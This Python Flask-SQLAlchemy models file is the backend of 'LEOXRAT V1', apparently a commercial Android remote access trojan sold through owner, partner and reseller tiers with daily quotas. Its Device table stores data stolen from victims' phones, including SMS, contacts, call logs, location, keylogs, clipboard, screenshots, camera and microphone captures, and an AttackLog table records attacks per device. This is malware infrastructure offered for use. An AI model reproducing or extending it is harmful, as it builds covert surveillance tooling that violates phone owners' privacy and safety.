from flask_sqlalchemy import SQLAlchemy
from datetime import datetime, timedelta
from werkzeug.security import generate_password_hash, check_password_hash
import secrets

db = SQLAlchemy()

class User(db.Model):
    __tablename__ = 'users'
    
    id = db.Column(db.Integer, primary_key=True)
    username = db.Column(db.String(80), unique=True, nullable=False, index=True)
    email = db.Column(db.String(120), unique=True, nullable=False, index=True)
    password_hash = db.Column(db.String(200), nullable=False)
    role = db.Column(db.String(20), nullable=False)  # owner, PT, RS, B
    api_key = db.Column(db.String(64), unique=True, nullable=False, default=lambda: secrets.token_hex(32))
    created_by = db.Column(db.Integer, db.ForeignKey('users.id'), nullable=True)
    created_at = db.Column(db.DateTime, default=datetime.utcnow)
    expired_at = db.Column(db.DateTime, nullable=False)
    last_login = db.Column(db.DateTime)
    login_count = db.Column(db.Integer, default=0)
    is_active = db.Column(db.Boolean, default=True)
    
    # Daily limits untuk ADD USER
    daily_add_count = db.Column(db.Integer, default=0)
    last_reset = db.Column(db.DateTime, default=datetime.utcnow)
    
    # Harga & Benefit
    price = db.Column(db.Integer, default=0)
    duration_type = db.Column(db.String(20), default='month')
    
    # Relationships
    devices = db.relationship('Device', backref='owner', lazy=True, cascade='all, delete-orphan')
    created_users = db.relationship('User', backref='creator', lazy=True, remote_side=[id])
    logs = db.relationship('Log', backref='user', lazy=True, cascade='all, delete-orphan')
    
    def set_password(self, password):
        self.password_hash = generate_password_hash(password)
    
    def check_password(self, password):
        return check_password_hash(self.password_hash, password)
    
    def is_owner(self):
        return self.role == 'owner'
    
    def is_pt(self):
        return self.role == 'PT'
    
    def is_rs(self):
        return self.role == 'RS'
    
    def is_buyer(self):
        return self.role == 'B'
    
    def can_add_user(self):
        if self.is_owner():
            return True
        if self.is_pt():
            return self.daily_add_count < 10
        if self.is_rs():
            return self.daily_add_count < 3
        return False
    
    def get_daily_limit(self):
        if self.is_owner():
            return 999999
        if self.is_pt():
            return 10
        if self.is_rs():
            return 3
        return 0
    
    def get_daily_remaining(self):
        return self.get_daily_limit() - self.daily_add_count
    
    def reset_daily_limit(self):
        if self.last_reset.date() < datetime.utcnow().date():
            self.daily_add_count = 0
            self.last_reset = datetime.utcnow()
            return True
        return False
    
    def get_role_name(self):
        roles = {
            'owner': '👑 OWNER',
            'PT': '💼 PARTNERSHIP',
            'RS': '🔄 RESELLER',
            'B': '👤 BUYER'
        }
        return roles.get(self.role, self.role)
    
    def get_benefits(self):
        benefits = []
        benefits.append("✅ Akses LEOXRAT V1")
        benefits.append("✅ Free Update Selamanya")
        benefits.append("✅ UNLIMITED DEVICES")
        
        if self.is_rs() or self.is_pt():
            benefits.append(f"✅ Bisa Add User ({self.get_daily_limit()}x/hari)")
            benefits.append("✅ Dapat Keuntungan (Jual User)")
        
        return benefits

class Device(db.Model):
    __tablename__ = 'devices'
    
    id = db.Column(db.Integer, primary_key=True)
    user_id = db.Column(db.Integer, db.ForeignKey('users.id'), nullable=False, index=True)
    device_id = db.Column(db.String(200), unique=True, nullable=False, index=True)
    device_name = db.Column(db.String(200))
    device_model = db.Column(db.String(200))
    android_version = db.Column(db.String(50))
    api_key = db.Column(db.String(64), nullable=False, index=True)
    last_online = db.Column(db.DateTime)
    created_at = db.Column(db.DateTime, default=datetime.utcnow)
    is_active = db.Column(db.Boolean, default=True)
    
    # Data dari device (real attack)
    sms_data = db.Column(db.Text, default='[]')
    contacts_data = db.Column(db.Text, default='[]')
    calls_data = db.Column(db.Text, default='[]')
    location_data = db.Column(db.Text, default='{}')
    apps_data = db.Column(db.Text, default='[]')
    files_data = db.Column(db.Text, default='[]')
    wifi_data = db.Column(db.Text, default='[]')
    notifications_data = db.Column(db.Text, default='[]')
    clipboard_data = db.Column(db.Text, default='')
    keylogs_data = db.Column(db.Text, default='[]')
    screenshot_data = db.Column(db.Text, default='[]')
    camera_data = db.Column(db.Text, default='[]')
    microphone_data = db.Column(db.Text, default='[]')
    
    attack_logs = db.relationship('AttackLog', backref='device', lazy=True, cascade='all, delete-orphan')
    
    def is_online(self):
        if not self.last_online:
            return False
        return (datetime.utcnow() - self.last_online).total_seconds() < 300
    
    def update_data(self, data_type, data):
        import json
        setattr(self, f'{data_type}_data', json.dumps(data))
        self.last_online = datetime.utcnow()
    
    def get_data(self, data_type):
        import json
        data = getattr(self, f'{data_type}_data', '[]')
        try:
            return json.loads(data)
        except:
            return []

class Log(db.Model):
    __tablename__ = 'logs'
    
    id = db.Column(db.Integer, primary_key=True)
    user_id = db.Column(db.Integer, db.ForeignKey('users.id'), nullable=False, index=True)
    action = db.Column(db.String(100))
    details = db.Column(db.Text)
    ip_address = db.Column(db.String(50))
    user_agent = db.Column(db.String(200))
    created_at = db.Column(db.DateTime, default=datetime.utcnow)

class AttackLog(db.Model):
    __tablename__ = 'attack_logs'
    
    id = db.Column(db.Integer, primary_key=True)
    device_id = db.Column(db.Integer, db.ForeignKey('devices.id'), nullable=False, index=True)
    user_id = db.Column(db.Integer, db.ForeignKey('users.id'), nullable=False)
    attack_type = db.Column(db.String(50))
    status = db.Column(db.String(20))
    result = db.Column(db.Text)
    created_at = db.Column(db.DateTime, default=datetime.utcnow)